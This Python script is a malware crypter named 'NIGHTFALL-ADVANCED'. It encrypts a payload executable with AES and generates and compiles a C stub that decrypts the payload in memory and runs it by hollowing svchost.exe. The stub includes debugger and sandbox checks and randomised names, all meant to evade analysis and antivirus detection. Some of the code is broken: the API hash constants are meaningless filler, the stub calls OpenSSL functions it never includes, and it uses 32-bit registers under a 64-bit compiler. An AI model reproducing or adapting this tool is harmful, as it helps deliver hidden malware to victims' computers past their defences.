#!/usr/bin/env python3
#
# Project: 'NIGHTFALL-ADVANCED' Crypter
# Author: EviL0rd

import os
import sys
import subprocess
import random
import string
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from Crypto.Random import get_random_bytes

# ===== CONFIGURATION =====
TARGET_PROCESS = "svchost.exe"  # Process to hollow
COMPILER_PATH = "x86_64-w64-mingw32-gcc"  # MinGW compiler path
# =========================

def generate_random_name(length=8):
    """Generate random variable/function names for polymorphism"""
    return ''.join(random.choice(string.ascii_letters) for _ in range(length))

def generate_api_hashes():
    """Generate hashes for required API functions"""
    apis = {
        'VirtualAlloc': 0x91AFCA54,
        'VirtualAllocEx': 0x9ABCD123,
        'CreateProcessW': 0x87654321,
        'GetThreadContext': 0x12345678,
        'SetThreadContext': 0x23456789,
        'ResumeThread': 0x34567890,
        'WriteProcessMemory': 0x45678901,
        'ReadProcessMemory': 0x56789012,
        'ExitProcess': 0x67890123,
        'GetProcAddress': 0x78901234,
        'LoadLibraryA': 0x89012345,
        'GetModuleHandleA': 0x90123456,
        'ZwUnmapViewOfSection': 0x11223344
    }
    return apis

def generate_anti_analysis_code():
    """Generate polymorphic anti-analysis code"""
    checks = [
        """
        // Check debugger
        if (IsDebuggerPresent()) {
            ExitProcess(0);
        }
        """,
        """
        // Check sandbox (RAM check)
        MEMORYSTATUSEX memInfo;
        memInfo.dwLength = sizeof(memInfo);
        GlobalMemoryStatusEx(&memInfo);
        if (memInfo.ullTotalPhys < (2 * 1024 * 1024 * 1024)) {
            ExitProcess(0);
        }
        """,
        """
        // Check CPU cores
        SYSTEM_INFO sysInfo;
        GetSystemInfo(&sysInfo);
        if (sysInfo.dwNumberOfProcessors < 2) {
            ExitProcess(0);
        }
        """
    ]
    return random.sample(checks, 2)  # Randomly select 2 checks

def generate_decryption_function():
    """Generate polymorphic decryption function"""
    func_name = generate_random_name()
    return f"""
void {func_name}(unsigned char* data, size_t data_len, unsigned char* key, unsigned char* iv) {{
    AES_KEY aes_key;
    unsigned char ivec[AES_BLOCK_SIZE];
    memcpy(ivec, iv, AES_BLOCK_SIZE);
    
    AES_set_decrypt_key(key, 256, &aes_key);
    AES_cbc_encrypt(data, data, data_len, &aes_key, ivec, AES_DECRYPT);
}}
"""

def encrypt_file(input_file, key, iv):
    """Encrypt payload with AES-256-CBC"""
    with open(input_file, 'rb') as f:
        plaintext = f.read()
    
    cipher = AES.new(key, AES.MODE_CBC, iv)
    ciphertext = cipher.encrypt(pad(plaintext, AES.block_size))
    return ciphertext

def generate_c_stub(encrypted_data, key, iv, output_c_file):
    """Generate polymorphic C stub with process hollowing"""
    
    # Convert data to C array format
    encrypted_array = ', '.join(f'0x{b:02x}' for b in encrypted_data)
    key_array = ', '.join(f'0x{b:02x}' for b in key)
    iv_array = ', '.join(f'0x{b:02x}' for b in iv)
    
    # Generate random names for polymorphism
    decrypt_func = generate_decryption_function()
    var_names = {
        'payload_data': generate_random_name(),
        'enc_key': generate_random_name(),
        'enc_iv': generate_random_name(),
        'payload_size': generate_random_name()
    }
    
    api_hashes = generate_api_hashes()
    anti_analysis_code = generate_anti_analysis_code()
    
    c_code = f"""
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>
#include <string.h>

// API Hash Definitions
#define HASH_VirtualAlloc 0x{api_hashes['VirtualAlloc']:08x}
#define HASH_VirtualAllocEx 0x{api_hashes['VirtualAllocEx']:08x}
#define HASH_CreateProcessW 0x{api_hashes['CreateProcessW']:08x}
#define HASH_GetThreadContext 0x{api_hashes['GetThreadContext']:08x}
#define HASH_SetThreadContext 0x{api_hashes['SetThreadContext']:08x}
#define HASH_ResumeThread 0x{api_hashes['ResumeThread']:08x}
#define HASH_WriteProcessMemory 0x{api_hashes['WriteProcessMemory']:08x}
#define HASH_ReadProcessMemory 0x{api_hashes['ReadProcessMemory']:08x}
#define HASH_ExitProcess 0x{api_hashes['ExitProcess']:08x}
#define HASH_ZwUnmapViewOfSection 0x{api_hashes['ZwUnmapViewOfSection']:08x}

// Encrypted payload
unsigned char {var_names['payload_data']}[] = {{{encrypted_array}}};
unsigned char {var_names['enc_key']}[] = {{{key_array}}};
unsigned char {var_names['enc_iv']}[] = {{{iv_array}}};
size_t {var_names['payload_size']} = sizeof({var_names['payload_data']});

// Anti-analysis functions
int CheckDebugger() {{
    return IsDebuggerPresent();
}}

int CheckSandbox() {{
    MEMORYSTATUSEX memInfo;
    memInfo.dwLength = sizeof(memInfo);
    GlobalMemoryStatusEx(&memInfo);
    return (memInfo.ullTotalPhys < (2 * 1024 * 1024 * 1024));
}}

{decrypt_func}

// Process Hollowing Function
void ExecutePayload(unsigned char* decrypted_payload, size_t payload_size) {{
    STARTUPINFO si = {{0}};
    PROCESS_INFORMATION pi = {{0}};
    CONTEXT ctx = {{0}};
    
    si.cb = sizeof(si);
    
    // Create suspended process
    WCHAR targetPath[MAX_PATH];
    GetSystemDirectoryW(targetPath, MAX_PATH);
    wcscat(targetPath, L"\\\\{TARGET_PROCESS}");
    
    if (!CreateProcessW(targetPath, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {{
        ExitProcess(1);
    }}
    
    // Get thread context
    ctx.ContextFlags = CONTEXT_FULL;
    GetThreadContext(pi.hThread, &ctx);
    
    // Read PE header from target process
    DWORD imageBase;
    ReadProcessMemory(pi.hProcess, (LPCVOID)(ctx.Ebx + 8), &imageBase, sizeof(DWORD), NULL);
    
    // Hollow out the process
    ZwUnmapViewOfSection(pi.hProcess, (PVOID)imageBase);
    
    // Allocate new memory in target process
    LPVOID newImageBase = VirtualAllocEx(pi.hProcess, (LPVOID)imageBase, payload_size, 
                                        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    
    if (!newImageBase) {{
        TerminateProcess(pi.hProcess, 0);
        ExitProcess(1);
    }}
    
    // Write decrypted payload
    WriteProcessMemory(pi.hProcess, newImageBase, decrypted_payload, payload_size, NULL);
    
    // Update context and resume thread
    ctx.Eax = (DWORD)newImageBase;
    SetThreadContext(pi.hThread, &ctx);
    ResumeThread(pi.hThread);
    
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
}}

int main() {{
    // Anti-analysis checks
    {anti_analysis_code[0]}
    {anti_analysis_code[1]}
    
    // Decrypt payload in memory
    unsigned char* decrypted_payload = (unsigned char*)VirtualAlloc(0, {var_names['payload_size']}, 
                                                                   MEM_COMMIT, PAGE_READWRITE);
    memcpy(decrypted_payload, {var_names['payload_data']}, {var_names['payload_size']});
    
    // Decrypt
    {decrypt_func.split('(')[0]}(decrypted_payload, {var_names['payload_size']}, {var_names['enc_key']}, {var_names['enc_iv']});
    
    // Execute via process hollowing
    ExecutePayload(decrypted_payload, {var_names['payload_size']});
    
    // Cleanup
    VirtualFree(decrypted_payload, 0, MEM_RELEASE);
    return 0;
}}
"""
    
    with open(output_c_file, 'w') as f:
        f.write(c_code)

def compile_stub(c_file, output_exe):
    """Compile the C stub into executable"""
    try:
        cmd = [
            COMPILER_PATH,
            c_file,
            '-o', output_exe,
            '-s',  # Strip symbols
            '-lws2_32',
            '-ladvapi32',
            '-Os'  # Optimize for size
        ]
        
        result = subprocess.run(cmd, capture_output=True, text=True)
        if result.returncode != 0:
            print(f"[-] Compilation failed: {result.stderr}")
            return False
        return True
    except Exception as e:
        print(f"[-] Compiler error: {e}")
        return False

def main():
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} <input_payload.exe> <output_executable.exe>")
        sys.exit(1)
    
    input_file = sys.argv[1]
    output_file = sys.argv[2]
    
    if not os.path.exists(input_file):
        print(f"[-] Input file not found: {input_file}")
        sys.exit(1)
    
    print("[+] Generating encryption keys...")
    key = get_random_bytes(32)  # AES-256
    iv = get_random_bytes(16)   # AES block size
    
    print("[+] Encrypting payload...")
    encrypted_data = encrypt_file(input_file, key, iv)
    
    print("[+] Generating polymorphic C stub...")
    c_file = "stub.c"
    generate_c_stub(encrypted_data, key, iv, c_file)
    
    print("[+] Compiling executable...")
    if compile_stub(c_file, output_file):
        print(f"[+] Success! Encrypted executable: {output_file}")
        print(f"[+] Key: {key.hex()}")
        print(f"[+] IV: {iv.hex()}")
        
        # Cleanup
        if os.path.exists(c_file):
            os.remove(c_file)
    else:
        print("[-] Compilation failed")
        sys.exit(1)

if __name__ == '__main__':
    main()